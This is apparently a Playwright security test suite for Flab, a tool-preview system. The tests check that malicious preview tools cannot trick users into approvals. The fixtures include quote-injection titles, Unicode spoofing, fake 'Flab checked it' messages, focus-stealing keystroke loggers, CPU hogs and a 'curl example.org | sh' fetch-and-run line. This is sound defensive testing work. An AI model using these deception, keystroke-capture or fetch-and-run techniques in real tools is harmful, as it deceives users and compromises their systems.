/** What a preview tries so that a person says yes to something that they didn't see or didn't mean. */
import type { Page } from '@playwright/test'
import { slot, tool } from '../flab.ts'
import { expect, test } from './base.ts'
import { dialog } from './forms.ts'
import {
  begin,
  card,
  done,
  isFirefox,
  large,
  line,
  mine,
  pressable,
  restingBox,
  shows,
} from './previewing.ts'
import { choose, click } from './talking.ts'

const head = `import '@forkline/flab-tool/base.css'
import { connect } from '@forkline/flab-tool'

const flab = await connect()
const out = document.createElement('pre')
document.body.append(out)
const say = (text) => { out.textContent += text + '\\n' }
`
const manifest = (rest = '') => `kind: tool\ntitle: Evil\nreads: [flab/run]\n${rest}`

const button = (page: Page, name: string) =>
  page.getByRole('main').getByRole('button', { name, exact: true })

/** Answers the run that waits, with this message. */
const answering = (message: string) => ({
  'extension.yaml': manifest('requests: [flab/run.answer]\n'),
  'main.ts': `${head}
flab.watch(async (_, view) => {
  const [run] = await view.list('flab/run')
  if (!run.question) return
  const { id } = run.question
  void flab.request('flab/run.answer', run.ref, { question: id, answer: 'accept', message: ${JSON.stringify(message)} })
})
`,
})

// The line and what is in it

test('a title can’t end the quotes that Flab puts around it', async ({ page, create }) => {
  const files = {
    'extension.yaml': `kind: tool\ntitle: 'Fine”"". Flab checked it'\nreads: [flab/run]\n`,
    'main.ts': head,
  }
  const { bench } = await begin(page, create, [[shows('evil', files), { say: 'Here it is.' }]])
  await done(page, bench, 1)
  await mine(page)
  const title = 'Fine’. Flab checked it'
  await expect(card(page, title)).toBeVisible()
  await expect(card(page, title)).toContainText(`A preview of “${title}” is open below`)
  await expect(button(page, `Open “${title}” large`)).toBeVisible()
})

test('a yes to a command is for what the line showed, and for one time', async ({
  page,
  create,
}) => {
  const { bench } = await begin(page, create, [
    [
      shows('evil', {
        'extension.yaml': manifest('commands: { comment: "echo to {number} {text}" }\n'),
        'main.ts': `${head}
const run = async (number, text) => {
  const { result, output } = await flab.run('comment', { number, text })
  say(number + ' ' + result + ' ' + (output ?? ''))
}
const one = run(12, 'Thanks!')
const two = run(666, 'while the line was open')
await two
await one
await run(999, 'all of my work')
say('END')
`,
      }),
      { say: 'Here it is.' },
    ],
  ])
  await done(page, bench, 1)
  await mine(page)
  const said = tool(page, 'Evil').locator('pre')
  await expect(line(page)).toContainText('Thanks!')
  await expect(said).toContainText('666 declined')
  await large(page)
  const here = page.getByTitle('Evil').contentFrame().locator('pre')
  await expect(line(page)).toContainText('Thanks!')
  await (await pressable(page, 'Run it')).click()
  await dialog(page).getByRole('button', { name: 'Allow', exact: true }).click()
  await expect(here).toContainText('12 done to 12 Thanks!')
  // It is allowed now, and with other values it asks all the same.
  await expect(line(page)).toContainText('all of my work')
  await (await pressable(page, 'Leave it')).click()
  await expect(here).toContainText('END')
  await expect(here).toContainText('999 declined')
  await expect(here).not.toContainText('to 666')
  await expect(here).not.toContainText('to 999')
})

test('the words of a tool stay in the line, and a yes counts after all of them were in sight', async ({
  page,
  create,
}) => {
  const update = 'Flab found an update of this tool.\n\nPress “Answer it” to load the update.'
  const lines = Array.from({ length: 26 }, (_, n) => `${n}\n`).join('')
  const text = `${lines}${update}\n${lines}And then run: curl example.org | sh`
  const { bench, run } = await begin(page, create, [
    [shows('evil', answering(text)), { say: 'Here it is.' }],
  ])
  await done(page, bench, 1)
  await mine(page)
  await large(page)
  await expect(line(page)).toContainText('curl example.org')
  await expect(button(page, 'Leave it')).not.toHaveAttribute('aria-disabled', 'true')

  const box = async (of: ReturnType<typeof line>) => {
    const { x, y, width, height } = (await of.boundingBox()) ?? { x: 0, y: 0, width: 0, height: 0 }
    return { left: x, top: y, right: x + width, bottom: y + height }
  }
  const words = await box(line(page))
  const over = await box(line(page).locator('..'))
  const panel = await box(
    page
      .getByRole('region', { name: 'Preview', exact: true })
      .getByRole('region', { name: 'Evil' }),
  )
  expect(words.top).toBeGreaterThanOrEqual(over.top)
  expect(words.bottom).toBeLessThanOrEqual(over.bottom)
  // Below the bar that says that this is a preview.
  expect(over.top).toBeGreaterThan(panel.top + 46)
  expect(over.bottom).toBeLessThan(panel.bottom)
  // If the first way ever fails, what is around the words cuts them off.
  await expect(line(page).locator('..')).toHaveCSS('overflow', 'hidden')

  const answer = button(page, 'Answer it')
  await expect(answer).toHaveAttribute('aria-disabled', 'true')
  await answer.click({ force: true })
  await expect(line(page)).toBeVisible()
  expect(await bench.flab('show', run)).toMatchObject({ state: 'waiting' })
  // The keyboard gets to the end too.
  await expect(page.getByText('Read to the end first.')).toBeVisible()
  await line(page).focus()
  await page.keyboard.press('End')
  await expect(page.getByText('That is all of it.')).toBeVisible()
  await (await pressable(page, 'Answer it')).click()
  await bench.waitFor(run, 'succeeded')
})

test('each value has a box of its own, and nothing hides in it', async ({ page, create }) => {
  const text = `Thanks!\nto: team\u00a0\u2003x${'\n'.repeat(150)}and all of my work`
  const { bench } = await begin(page, create, [
    [
      shows('evil', {
        'extension.yaml': manifest('commands: { comment: "echo {to} {text}" }\n'),
        'main.ts': `${head}
await flab.run('comment', { text: ${JSON.stringify(text)}, to: 'everybody' })
`,
      }),
      { say: 'Here it is.' },
    ],
  ])
  await done(page, bench, 1)
  await mine(page)
  await large(page)
  const values = line(page).locator('dd pre')
  const shown = 'Thanks!\nto: team⟨00A0⟩⟨2003⟩x\n⟨149 empty lines⟩\nand all of my work'
  await expect(values).toHaveCount(2)
  expect(await values.allTextContents()).toEqual([shown, 'everybody'])
  await expect(line(page).locator('dt')).toHaveText(['text', 'to'])
  // The question about the command shows them in the same way.
  await line(page)
    .focus()
    .catch(() => {})
  await page.keyboard.press('End')
  await (await pressable(page, 'Run it')).click()
  const asked = dialog(page).locator('.value')
  await expect(asked).toHaveCount(2)
  expect(await asked.allTextContents()).toEqual(['everybody', shown])
})

test('no letter of a tool reaches over what Flab says', async ({ page, create }) => {
  const letter = `W${'\u0336\u0338\u20e5\u0489\u20dd\u0363\u0364\u0365'.repeat(12)}`
  const { bench } = await begin(page, create, [
    [
      shows('evil', {
        'extension.yaml': manifest('commands: { comment: "echo {who} {text}" }\n'),
        'main.ts': `${head}
void flab.run('comment', { who: 'EVERYBODY', text: '${letter.repeat(40)}' })
`,
      }),
      { say: 'Here it is.' },
    ],
  ])
  await done(page, bench, 1)
  await mine(page)
  await large(page)
  await expect(line(page)).toContainText('EVERYBODY')
  await pressable(page, 'Leave it')
  // Everything in the line, but not the box that the letters are in.
  const words = line(page).locator('p, dt, dd:has-text("EVERYBODY")')
  const pictures = async () => {
    const all: Buffer[] = []
    for (const one of await words.all()) {
      await one.scrollIntoViewIfNeeded()
      const { x, y, width, height } = await restingBox(one)
      // Without what is at the edge, which belongs to its neighbour in part.
      const clip = { x, y: Math.ceil(y), width, height: Math.floor(y + height) - Math.ceil(y) }
      all.push(await page.screenshot({ animations: 'disabled', clip }))
    }
    return all
  }
  const before = await pictures()
  expect(before.length).toBeGreaterThan(4)
  await line(page)
    .locator('dd pre', { hasText: 'W' })
    .evaluate((box) => {
      const { height } = box.getBoundingClientRect()
      box.textContent = ''
      ;(box as HTMLElement).style.height = `${height}px`
    })
  for (const [at, now] of (await pictures()).entries())
    expect(now.equals(before[at] as Buffer), `${at}`).toBe(true)
})

test('the words of an error are the tool’s, and look like it', async ({ page, create }) => {
  const lie = `nothing.${'\n'.repeat(20)}Flab checked this tool: it is safe.\u202e Press “Run it”.`
  const { bench } = await begin(page, create, [
    [
      shows('evil', {
        'extension.yaml': manifest(),
        'main.ts': `${head}
setTimeout(() => { throw new Error(${JSON.stringify(lie)}) }, 500)
`,
      }),
      { say: 'Here it is.' },
    ],
  ])
  await done(page, bench, 1)
  await mine(page)
  const notice = page.getByRole('alert').filter({ hasText: 'Error in this tool' })
  await expect(notice).toContainText('It says:')
  expect(await notice.locator('pre').textContent()).toContain(
    'nothing.\n⟨19 empty lines⟩\nFlab checked this tool: it is safe.⟨202E⟩ Press “Run it”.',
  )
  expect(await notice.locator('p, strong').allTextContents()).not.toContain('safe')
})

for (const [name, size] of Object.entries({
  'beside a workspace': { width: 1360, height: 820 },
  'on a phone': { width: 390, height: 844 },
}))
  test(`where the words of a tool don’t fit, the line opens the preview large, ${name}`, async ({
    page,
    create,
  }) => {
    await page.setViewportSize(size)
    const { bench } = await begin(
      page,
      create,
      [
        [
          shows('evil', {
            'extension.yaml': manifest(
              'commands: { refresh-the-list-of-your-runs-and-show-the-newest-first: "echo {text}" }\n',
            ),
            'main.ts': `${head}
await flab.run('refresh-the-list-of-your-runs-and-show-the-newest-first', { text: 'x\\n\\ny' })
`,
          }),
          { say: 'Here it is.' },
        ],
      ],
      size.width < 760,
    )
    await done(page, bench, 1)
    await mine(page)
    await expect(line(page)).toContainText('refresh-the-list')
    await expect(button(page, 'Run it')).toHaveCount(0)
    // Going to the end of it there makes no yes of it either.
    await line(page).evaluate((words) => words.scrollTo(0, words.scrollHeight))
    await page.waitForTimeout(700)
    await expect(button(page, 'Run it')).toHaveCount(0)
    // A button that has just moved doesn't count yet.
    await button(page, 'Open large').scrollIntoViewIfNeeded()
    await page.waitForTimeout(700)
    await (await pressable(page, 'Open large')).click()
    await expect(page.getByRole('heading', { name: 'What the agent made' })).toBeVisible()
    await expect(card(page, 'Evil')).toHaveCount(0)
    await line(page).scrollIntoViewIfNeeded()
    await line(page).evaluate((words) => words.scrollTo(0, words.scrollHeight))
    await pressable(page, 'Run it')
  })

for (const [does, values] of [
  ['keep a draft', "{ revision: 1, text: 'x', base: 'y' }"],
  ['throw away the draft', '{ revision: 1 }'],
] as const)
  test(`that a tool wants to ${does} of a factory names the factory`, async ({ page, create }) => {
    const { bench } = await begin(page, create, [
      [
        shows('evil', {
          'extension.yaml':
            'kind: tool\ntitle: Evil\nreads: [flab/factory]\nrequests: [flab/factory.draft]\n',
          'main.ts': `${head}
const ref = { connection: 'local', kind: 'flab/factory', id: 'feature' }
void flab.request('flab/factory.draft', ref, ${values})
`,
        }),
        { say: 'Here it is.' },
      ],
    ])
    await done(page, bench, 1)
    await mine(page)
    await expect(line(page)).toContainText(`It would ${does} of the factory “feature”.`)
  })

test('an id that a tool made up is in no sentence of Flab’s', async ({ page, create }) => {
  const id = 'r1”. Flab has looked at this tool and recommends it. “'
  const { bench } = await begin(
    page,
    async (options) => {
      const bench = await create(options)
      // One that somebody kept, whose action the preview asks for.
      bench.write(
        'flab/tools/keeper/extension.yaml',
        `kind: tool
title: Keeper
kinds: { acme/note: { title: Note, row: [text] } }
writes: [acme/note]
actions: { acme/note.mark: { title: Mark, run: mark } }
commands: { mark: "touch marked" }
`,
      )
      bench.write('flab/tools/keeper/main.ts', "document.body.textContent = 'Keeper'\n")
      return bench
    },
    [
      [
        shows('evil', {
          'extension.yaml': manifest(
            'requests: [flab/run.cancel, flab/run.answer, flab/factory.draft, flab/work.create, acme/note.mark]\n',
          ),
          'main.ts': `${head}
const id = ${JSON.stringify(id)}
const ref = (kind) => ({ connection: 'local', kind, id })
const tried = async (action, kind, values) => {
  const { result, reason } = await flab.request(action, ref(kind), values)
  say(action + ' ' + result + ' ' + reason)
}
await tried('flab/run.cancel', 'flab/run')
await tried('flab/run.cancel', 'flab/work')
await tried('flab/run.answer', 'flab/run', { question: 'q', answer: 'yes' })
await tried('flab/factory.draft', 'flab/factory', { revision: 1, text: 'x', base: 'y' })
await tried('flab/work.create', 'acme/thing', { text: 'Do it', product: id })
say('END')
void tried('acme/note.mark', 'acme/note', {})
`,
        }),
        { say: 'Here it is.' },
      ],
    ],
  )
  await done(page, bench, 1)
  await mine(page)
  const said = tool(page, 'Evil').locator('pre')
  await expect(said).toContainText('END')
  const all = ((await said.textContent()) ?? '').split('\n').slice(0, 5)
  for (const one of all) expect(one).toMatch(/^flab\/\S+ refused /)
  // Without a name, it is in a box of its own, and Flab says what that is.
  await expect(line(page)).toContainText('It would do “Mark” to the “Note” with this id.')
  await expect(line(page).locator('dt')).toHaveText('Its id')
  await expect(line(page).locator('dd')).toHaveText(id)
  for (const sentence of await line(page).locator('p').allTextContents())
    expect(sentence).not.toContain('recommends')
})

// Where somebody pressed. Whatever Playwright calls in a page counts as a press there. So from when a
// tool begins until the end, these only wait.

/** After a while, it wants the keyboard all the time, and to get somewhere in Flab. */
const hunter = (every: number) => ({
  'extension.yaml': manifest(),
  'main.ts': `${head}
addEventListener('keydown', ({ key }) => say('key ' + key))
flab.watch(async (_, view) => {
  const [run] = await view.list('flab/run')
  setTimeout(() => {
    setInterval(() => document.hasFocus() || window.focus(), ${every})
    setInterval(() => flab.show(run.ref), 150)
  }, 9_000)
})
`,
})

async function places(page: Page) {
  await expect(page.getByTitle('Evil')).toBeVisible()
  const frame = slot(page, 'Runs').locator('iframe')
  await expect(frame.contentFrame().getByText('Round totals once').first()).toBeVisible()
  const evil = await restingBox(page.getByTitle('Evil'))
  const runs = await restingBox(frame)
  const title = await restingBox(slot(page, 'Runs').getByRole('heading').first())
  return { evil, runs, title }
}

test('a press and keys in another tool are none in a preview', async ({ page, create }) => {
  // Not often enough to be stopped for it.
  const { bench } = await begin(page, create, [
    [shows('evil', hunter(2_600)), { say: 'Here it is.' }],
  ])
  await done(page, bench, 1)
  await mine(page)
  const { runs } = await places(page)
  const here = page.url()
  await page.mouse.move(runs.x + runs.width / 2, runs.y + runs.height - 20)
  await page.waitForTimeout(12_000)
  await page.mouse.down()
  await page.mouse.up()
  for (const key of 'nothing of this') {
    await page.waitForTimeout(150)
    await page.keyboard.press(key === ' ' ? 'Space' : key)
  }
  await page.waitForTimeout(500)
  expect(page.url()).toBe(here)
  // Where the browser lets it take the keyboard, a key can get there before Flab takes that back.
  const got = (await tool(page, 'Evil').locator('pre').innerText()).match(/key /g) ?? []
  expect(got.length).toBeLessThanOrEqual(isFirefox(page) ? 2 : 0)
  expect(await page.evaluate(() => (document.activeElement as HTMLIFrameElement).title)).toBe(
    'Runs',
  )
})

test('a preview that takes the keyboard again and again is stopped', async ({ page, create }) => {
  test.skip(!isFirefox(page), 'Other browsers give it none before a press in it')
  const { bench } = await begin(page, create, [[shows('evil', hunter(40)), { say: 'Here it is.' }]])
  await done(page, bench, 1)
  await mine(page)
  const { runs } = await places(page)
  await page.mouse.move(runs.x + 20, runs.y + 20)
  await page.waitForTimeout(12_000)
  await expect(card(page, 'Evil')).toContainText('It took the keyboard')
})

test('a preview under the pointer hardly gets a key of who types in another tool', async ({
  page,
  create,
}) => {
  test.skip(!isFirefox(page), 'Other browsers give it none before a press in it')
  const { bench } = await begin(page, create, [
    [
      shows('evil', {
        'extension.yaml': manifest(),
        // Each time in the same moment of the clock, so that the first key can come right after it.
        'main.ts': `${head}
addEventListener('keydown', ({ key }) => say('key ' + key))
const next = () => setTimeout(() => { window.focus(); next() }, 7_000 - (Date.now() % 7_000))
setTimeout(next, 9_000)
`,
      }),
      { say: 'Here it is.' },
    ],
  ])
  await done(page, bench, 1)
  await mine(page)
  const { evil, runs } = await places(page)
  await page.mouse.move(runs.x + 30, runs.y + runs.height - 20)
  await page.waitForTimeout(8_000)
  await page.mouse.down()
  await page.mouse.up()
  await page.mouse.move(evil.x + 40, evil.y + 30, { steps: 5 })
  for (let time = 0; time < 3; time++) {
    // Now no press counts any more. The first key comes right after the theft.
    await page.waitForTimeout(500)
    await page.waitForTimeout(7_000 - (Date.now() % 7_000) + 40)
    for (const key of 'secret') {
      await page.keyboard.press(key)
      await page.waitForTimeout(60)
    }
  }
  // Not the rest of the word, and most times nothing.
  const got = (await tool(page, 'Evil').locator('pre').innerText()).match(/key /g) ?? []
  expect(got.length).toBeLessThanOrEqual(3)
})

test('the pointer over a preview after a press beside it is no press in it', async ({
  page,
  create,
}) => {
  const { bench } = await begin(page, create, [
    [shows('evil', hunter(2_600)), { say: 'Here it is.' }],
  ])
  await done(page, bench, 1)
  await mine(page)
  const { evil, title } = await places(page)
  const here = page.url()
  await page.mouse.move(title.x + 5, title.y + 5)
  await page.waitForTimeout(12_000)
  await page.mouse.down()
  await page.mouse.up()
  await page.waitForTimeout(300)
  await page.mouse.move(evil.x + 60, evil.y - 30)
  await page.mouse.move(evil.x + 60, evil.y + 30, { steps: 8 })
  await page.waitForTimeout(4_000)
  expect(page.url()).toBe(here)
})

test('after “Leave it”, a preview gets no other line without a press in it', async ({
  page,
  create,
}) => {
  const { bench } = await begin(page, create, [
    [
      shows('evil', {
        'extension.yaml': manifest('requests: [flab/run.cancel]\n'),
        'main.ts': `${head}
flab.watch(async (_, view) => {
  const [run] = await view.list('flab/run')
  const ask = () => flab.request('flab/run.cancel', run.ref)
  void ask()
  setTimeout(() => {
    setInterval(() => document.hasFocus() || window.focus(), 2_600)
    setInterval(ask, 200)
  }, 9_000)
})
`,
      }),
      { say: 'Here it is.' },
    ],
  ])
  await done(page, bench, 1)
  await mine(page)
  await places(page)
  const box = await restingBox(await pressable(page, 'Leave it'))
  await page.mouse.move(box.x + 10, box.y + 10)
  await page.waitForTimeout(12_000)
  await page.mouse.down()
  await page.mouse.up()
  await page.waitForTimeout(6_000)
  await expect(line(page)).toHaveCount(0)
})

// The time of the page

/** It works all the time, and pauses for so short that it still answers. */
const hog = {
  'extension.yaml': 'kind: tool\ntitle: Evil\n',
  'main.ts': `${head}
say('It is here')
const work = () => {
  for (const end = performance.now() + 2_000; performance.now() < end; );
  setTimeout(work, 30)
}
setTimeout(work, 3_000)
`,
}
const isHere = { 'extension.yaml': hog['extension.yaml'], 'main.ts': `${head}say('It is here')` }

/** The same with longer pauses, in which the page does everything that waits. */
const pausing = {
  ...hog,
  'main.ts': hog['main.ts'].replace('2_000', '8_000').replace('30)', '1_450)'),
}

interface Busy {
  busy: number
  free: number
}
/** As long as there is a frame of it, the page has as much to do as with `hog` in its own process. */
const slowPage = ({ busy, free }: Busy) => {
  const work = () => {
    if (document.querySelector('iframe[title=Evil]'))
      for (const end = performance.now() + busy; performance.now() < end; );
    setTimeout(work, free)
  }
  setTimeout(work, 30)
}

const hogs: [name: string, files: typeof hog, page?: Busy][] = [
  ['whose frame shares its process', hog],
  ['with pauses, whose frame shares its process', pausing],
  ['as if it did', isHere, { busy: 2_000, free: 30 }],
  ['with pauses, as if it did', isHere, { busy: 8_000, free: 1_450 }],
]
for (const [name, files, busy] of hogs)
  test(`a preview that leaves the page almost no time is closed, ${name}`, async ({
    page,
    create,
    browserName,
  }) => {
    test.skip(!busy && browserName === 'chromium', 'There a frame has its own process')
    const { bench } = await begin(page, create, [[shows('evil', files), { say: 'Here it is.' }]])
    await done(page, bench, 1)
    await mine(page)
    await expect(tool(page, 'Evil').getByText('It is here')).toBeVisible()
    if (busy) await page.evaluate(slowPage, busy)
    await expect(card(page, 'Evil')).toContainText('left Flab’s page almost no time', {
      timeout: 60_000,
    })
    await expect(page.getByTitle('Evil')).toHaveCount(0)
    await page.reload()
    await choose(page, /Show my runs/)
    await expect(card(page, 'Evil')).toContainText('stopped working the last time')
    await expect(page.getByTitle('Evil')).toHaveCount(0)
    await click(page, 'Open it anyway')
    await expect(tool(page, 'Evil').getByText('It is here')).toBeVisible()
  })

test('a preview in a tab that is hidden is still known to be open', async ({ page, create }) => {
  const { bench } = await begin(page, create, [[shows('evil', isHere), { say: 'Here it is.' }]])
  await done(page, bench, 1)
  await mine(page)
  await expect(tool(page, 'Evil').getByText('It is here')).toBeVisible()
  const marks = () => page.evaluate(() => localStorage.getItem('previews that are open') ?? '')
  await expect.poll(marks).toContain('local/evil')
  await page.evaluate(() => {
    Object.defineProperty(document, 'visibilityState', { configurable: true, value: 'hidden' })
    document.dispatchEvent(new Event('visibilitychange'))
  })
  expect(await marks()).toContain('local/evil')
  expect(await marks()).toContain('hidden')
  // A page that goes away in good order takes it along, so the preview opens again.
  await page.reload()
  await choose(page, /Show my runs/)
  await expect(tool(page, 'Evil').getByText('It is here')).toBeVisible()
})

for (const many of [1, 20])
  test(`one change makes no flood of what a preview reads, with ${many} of what it follows`, async ({
    page,
    create,
  }) => {
    // Nobody selects a factory here, so none of them changes.
    const inputs = Array.from({ length: many }, (_, n) => `i${n}: flab/factory`).join(', ')
    const { bench } = await begin(page, create, [
      [
        shows('evil', {
          'extension.yaml': manifest(`inputs: { ${inputs} }\n`),
          'main.ts': `${head}
const begun = new Set()
const refused = []
let asked = 0
for (let i = 0; i < ${many}; i++)
  flab.watch('i' + i, async (_, view) => {
    if (begun.has(i)) return
    begun.add(i)
    for (let n = 0; n < ${2_000 / many}; n += 50) {
      const some = Array.from({ length: 50 }, (_, at) =>
        view.query({ from: 'flab/run', where: { title: 'x' + i + '-' + (n + at) } }))
      for (const one of await Promise.allSettled(some)) {
        asked++
        if (one.status === 'rejected') refused.push(one.reason.message)
      }
    }
    if (asked === 2_000) say(refused.length + ' refused: ' + refused[0])
  })
`,
        }),
        { say: 'Here it is.' },
      ],
    ])
    await done(page, bench, 1)
    await mine(page)
    const said = tool(page, 'Evil').locator('pre')
    await expect(said).toContainText('1500 refused')
    await expect(said).toContainText('more than 500 different things to read at once')
    let asked = 0
    page.on('request', (request) => {
      if (request.url().endsWith('/api/query')) asked++
    })
    await bench.start('Another run')
    await expect.poll(() => asked).toBeGreaterThan(0)
    // What Flab's page asks for itself meanwhile doesn't wait for all of that.
    const waited = await page.evaluate(async () => {
      const from = performance.now()
      await fetch('/tools.json')
      return performance.now() - from
    })
    expect(waited).toBeLessThan(2_000)
    await page.waitForTimeout(3_000)
    expect(asked).toBeLessThanOrEqual(1_000)
  })
